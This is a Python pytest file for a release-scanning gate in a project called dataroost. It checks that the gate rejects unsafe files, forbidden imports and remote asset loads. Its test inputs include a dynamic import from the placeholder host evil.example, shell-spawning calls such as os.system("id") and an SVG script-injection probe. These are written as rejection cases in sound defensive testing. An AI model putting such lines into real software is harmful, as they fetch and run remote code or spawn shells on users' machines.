from __future__ import annotations

import os
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO_ROOT))

from tools import scan_release  # noqa: E402

from dataroost.gatecheck import scan_package  # noqa: E402


def _write(root: Path, relative: str, content: str | bytes, mode: int = 0o644) -> Path:
    target = root / relative
    target.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, bytes):
        target.write_bytes(content)
    else:
        target.write_text(content, encoding="utf-8")
    os.chmod(target, mode)
    return target


def test_clean_release_tree_passes(tmp_path):
    root = tmp_path / "release"
    _write(root, "app.py", "import json\nimport starlette\nimport uvicorn\nfrom . import helper\nimport localtool\n")
    _write(root, "localtool.py", "VALUE = 1\n")
    _write(root, "helper/__init__.py", "")
    _write(root, "index.html", '<!doctype html><script src="/admin/app.js"></script><link href="/a.css" rel="stylesheet">')
    _write(root, "app.js", 'const docUrl = "https://vuejs.org/error-reference/"; console.log("ok")\n')
    _write(root, "style.css", "body { color: #111; font-family: system-ui, sans-serif; }\n")
    _write(root, "icon.svg", '<svg xmlns="http://www.w3.org/2000/svg"><rect width="4" height="4"/></svg>')
    _write(root, "config.toml", "[server]\nport = 8787\n")
    _write(root, "README.md", "# dataroost\n")
    _write(root, "LICENSE.txt", "MIT\n")
    _write(root, "schema.sql", "CREATE TABLE t (id INTEGER);\n")
    issues = scan_release.scan_release(root)
    assert issues == [], [str(issue) for issue in issues]


@pytest.mark.parametrize(
    "relative,content",
    [
        ("lib.so", "not really binary"),
        ("module.pyc", "text"),
        ("font.woff2", "text"),
        ("image.png", "text"),
        ("LICENSE", "no extension"),
        (".env", "SECRET=1"),
        ("node_modules/pkg/index.js", "x"),
        ("__pycache__/x.py", "x = 1\n"),
        (".git/config", "x"),
    ],
)
def test_forbidden_paths_and_extensions(tmp_path, relative, content):
    root = tmp_path / "release"
    _write(root, "ok.py", "x = 1\n")
    _write(root, relative, content)
    issues = scan_release.scan_release(root)
    assert issues, f"expected issue for {relative}"


def test_executable_bits_symlinks_and_binary_content(tmp_path):
    root = tmp_path / "release"
    _write(root, "run.py", "x = 1\n", mode=0o755)
    assert any("可执行权限位" in i.message for i in scan_release.scan_release(root))

    root2 = tmp_path / "release2"
    _write(root2, "real.py", "x = 1\n")
    (root2 / "link.py").symlink_to(root2 / "real.py")
    assert any("符号链接" in i.message for i in scan_release.scan_release(root2))

    root3 = tmp_path / "release3"
    _write(root3, "fake.txt", b"\x7fELF\x02\x01\x01\x00")
    assert any("二进制" in i.message for i in scan_release.scan_release(root3))

    root4 = tmp_path / "release4"
    _write(root4, "nul.js", b"console.log('a\x00b')")
    assert any("NUL" in i.message for i in scan_release.scan_release(root4))

    root5 = tmp_path / "release5"
    _write(root5, "bad.md", b"\xff\xfe\x00bad")
    assert any("UTF-8" in i.message or "NUL" in i.message for i in scan_release.scan_release(root5))


@pytest.mark.parametrize(
    "source",
    [
        "import subprocess\n",
        "def f():\n    import subprocess\n",
        "from ctypes import CDLL\n",
        "import cffi\n",
        "import pty\n",
        "import multiprocessing\n",
        'import os\nos.system("id")\n',
        'import os as o\no.popen("id")\n',
        "from os import execv\n",
        "from os import *\n",
        "import os\nos.spawnvp(0, 'x', [])\n",
        'import os\nos.posix_spawn("x", [])\n',
        'import os\nos.fork()\n',
        '__import__("subprocess")\n',
        'import importlib\nimportlib.import_module("subprocess")\n',
        "import requests\n",
        "import anyio\n",
        "import django\n",
        'import asyncio\nasyncio.create_subprocess_exec("x")\n',
    ],
)
def test_python_gate_rejects_forbidden_imports_and_calls(tmp_path, source):
    root = tmp_path / "release"
    _write(root, "bad.py", source)
    issues = scan_release.scan_release(root)
    assert issues, f"source should be rejected:\n{source}"


def test_python_gate_allows_relative_and_local_sibling_imports(tmp_path):
    root = tmp_path / "release"
    _write(root, "pkg/__init__.py", "")
    _write(root, "pkg/a.py", "from . import b\nfrom .b import X\nimport json, sqlite3, hashlib, ssl, secrets\n")
    _write(root, "pkg/b.py", "X = 1\n")
    _write(root, "tool.py", "import scan_helper\n")
    _write(root, "scan_helper.py", "Y = 2\n")
    issues = scan_release.scan_release(root)
    assert issues == [], [str(i) for i in issues]


@pytest.mark.parametrize(
    "relative,content",
    [
        ("index.html", '<script src="https://cdn.jsdelivr.net/npm/vue"></script>'),
        ("index.html", '<link rel="stylesheet" href="//fonts.googleapis.com/css?family=Inter">'),
        ("index.html", '<style>@font-face { font-family: X; src: url(/x.woff2); }</style>'),
        ("style.css", "@font-face { font-family: X; src: url(/x.woff2); }"),
        ("style.css", ".x { background: url(https://example.com/a.png); }"),
        ("style.css", "@import url(//cdn.example.com/a.css);"),
        ("style.css", ".x { font-family: 'X'; src: url(/x.ttf); }"),
        ("app.js", "WebAssembly.instantiate(bytes)"),
        ("app.js", "//# sourceMappingURL=app.js.map"),
        ("app.js", 'const u = "https://fonts.gstatic.com/x"'),
        ("app.js", 'import("https://evil.example/mod.js")'),
        ("app.js", 'import x from "https://evil.example/mod.js"'),
        ("app.html", "<style>.a{background:url(data:font/woff2;base64,AAAA)}</style>"),
    ],
)
def test_frontend_asset_gate(tmp_path, relative, content):
    root = tmp_path / "release"
    _write(root, relative, content)
    issues = scan_release.scan_release(root)
    assert issues, f"asset should be rejected: {relative}: {content}"


def test_svg_script_and_cdn_rejected(tmp_path):
    root = tmp_path / "release"
    _write(root, "a.svg", '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')
    _write(root, "b.svg", '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://cdn.jsdelivr.net/x.png"/></svg>')
    issues = scan_release.scan_release(root)
    assert len(issues) >= 2


def test_built_frontend_and_actual_sources_pass_gates():
    web_dir = REPO_ROOT / "server" / "dataroost" / "web"
    assert (web_dir / "admin" / "index.html").is_file()
    assert (web_dir / "sdk" / "dataroost-sync.esm.js").is_file()
    assert (web_dir / "sdk" / "dataroost-sync.iife.js").is_file()

    # Scan the built static tree on its own (no __pycache__ involved).
    issues = scan_release.scan_release(web_dir)
    assert issues == [], [str(issue) for issue in issues]

    # AST scan every runtime Python source file and every gate tool.
    py_files = [
        *sorted((REPO_ROOT / "server" / "dataroost").rglob("*.py")),
        REPO_ROOT / "tools" / "runtime_gate.py",
        REPO_ROOT / "tools" / "scan_release.py",
        REPO_ROOT / "tools" / "build_release.py",
    ]
    for path in py_files:
        rel = path.relative_to(REPO_ROOT).as_posix()
        assert scan_release.scan_python_file(path, rel) == [], rel

    assert scan_package(REPO_ROOT / "server" / "dataroost") == []
